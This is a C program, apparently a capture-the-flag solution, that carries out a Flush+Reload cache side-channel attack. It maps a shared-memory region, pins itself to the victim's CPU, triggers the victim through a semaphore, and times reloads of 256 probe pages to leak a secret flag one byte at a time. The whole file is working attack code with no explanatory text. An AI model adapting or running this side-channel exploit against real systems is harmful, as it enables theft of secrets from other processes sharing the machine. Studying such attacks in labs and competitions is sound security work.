#define _GNU_SOURCE

#include <emmintrin.h>
#include <errno.h>
#include <fcntl.h>
#include <immintrin.h>
#include <sched.h>
#include <semaphore.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <time.h>
#include <unistd.h>
#include <x86intrin.h>

#define PAGE_SIZE 	0x1000
#define PAGE_COUNT 	256
#define FLAG_MAX 	128
#define REPETITIONS 5

#define SHM_NAME "/cookie"

struct shared_mem_t {
    sem_t sem;
    size_t idx;
    int pinned_cpu;
    char pad[0xFD4];
    char memory[PAGE_SIZE * PAGE_COUNT];
};

static inline
void pin_cpu(int cpu)
{
    cpu_set_t set;

    if (cpu < 0 || cpu >= CPU_SETSIZE) {
        fprintf(stderr, "invalid pinned CPU: %d\n", cpu);
        exit(EXIT_FAILURE);
    }

    CPU_ZERO(&set);
    CPU_SET(cpu, &set);

    if (sched_setaffinity(0, sizeof(set), &set) == -1) {
        perror("sched_setaffinity");
        exit(EXIT_FAILURE);
    }
}

static inline
int open_shm_retry(void)
{
    const int attempts = 200;

    for (int i = 0; i < attempts; i++) {
        int fd = shm_open(SHM_NAME, O_RDWR, 0);

        if (fd != -1)
            return fd;

        if (errno != ENOENT) {
            perror("shm_open(/cookie)");
            exit(EXIT_FAILURE);
        }

        usleep(50000);
    }

    fprintf(stderr, "shared memory %s not found\n", SHM_NAME);
    exit(EXIT_FAILURE);
}

static inline
struct shared_mem_t *init_shm(void)
{
    int fd = open_shm_retry();

    struct shared_mem_t *p = mmap((void *)0xb17e000,
                                  sizeof(struct shared_mem_t),
                                  PROT_READ | PROT_WRITE,
                                  MAP_SHARED, fd, 0);
    close(fd);

    if (p == MAP_FAILED) {
        perror("mmap");
        exit(EXIT_FAILURE);
    }

    return p;
}

static inline
uint64_t reload_time(volatile unsigned char *addr)
{
    unsigned int aux;
    uint64_t start;
    uint64_t end;
    volatile unsigned char value;

    _mm_lfence();
    start = __rdtscp(&aux);
    _mm_lfence();

    value = *addr;
    (void)value;

    _mm_lfence();
    end = __rdtscp(&aux);
    _mm_lfence();

    _mm_clflush((const void *)addr);
    _mm_mfence();

    return end - start;
}

static inline
void flush_pages(volatile unsigned char *memory)
{
    for (int i = 0; i < PAGE_COUNT; i++)
        _mm_clflush((const void *)(memory + (size_t)i * PAGE_SIZE));

    _mm_mfence();
}

static inline
void materialize_pages(volatile unsigned char *memory)
{
    for (int i = 0; i < PAGE_COUNT; i++)
        memory[(size_t)i * PAGE_SIZE] = i ^ (PAGE_COUNT + 1);

    _mm_mfence();
}

static inline
void measure_timings(volatile unsigned char *memory,
                     uint64_t timings[PAGE_COUNT])
{
    for (size_t i = 0; i < PAGE_COUNT; i++)
        timings[i] = reload_time(memory + i * PAGE_SIZE);
}

static inline
unsigned char leak_byte(struct shared_mem_t *shm, size_t idx)
{
    uint64_t timings[PAGE_COUNT];
    unsigned int votes[PAGE_COUNT] = {0};
    volatile unsigned char *memory =
        (volatile unsigned char *)shm->memory;

    for (int r = 0; r < REPETITIONS; r++) {
        shm->idx = idx;
        flush_pages(memory);

        if (sem_post(&shm->sem) == -1) {
            perror("sem_post");
            exit(EXIT_FAILURE);
        }

        usleep(200);
        measure_timings(memory, timings);

        size_t best = 0;
        for (size_t page = 1; page < PAGE_COUNT; page++)
            if (timings[page] < timings[best])
                best = page;

        votes[best]++;
    }

    size_t winner = 0;
    for (size_t page = 1; page < PAGE_COUNT; page++)
        if (votes[page] > votes[winner])
            winner = page;

    return winner;
}

int main(void)
{
    struct shared_mem_t *shm;
    unsigned char recovered[FLAG_MAX + 1];
    volatile unsigned char *memory;
    
    shm = init_shm();

    usleep(100000);
    pin_cpu(shm->pinned_cpu);

    memory = (volatile unsigned char *)shm->memory;
    materialize_pages(memory);

    for (int round = 1; round <= 5; round++) {
        memset(recovered, 0, sizeof(recovered));

        for (size_t pos = 0; pos < FLAG_MAX; pos++) {
            recovered[pos] = leak_byte(shm, pos);           
            fflush(stdout);

            if (recovered[pos] == '}')
                break;
        }

        recovered[FLAG_MAX] = '\0';
        printf("\n%s\n", recovered);
    }

    return 0;
}
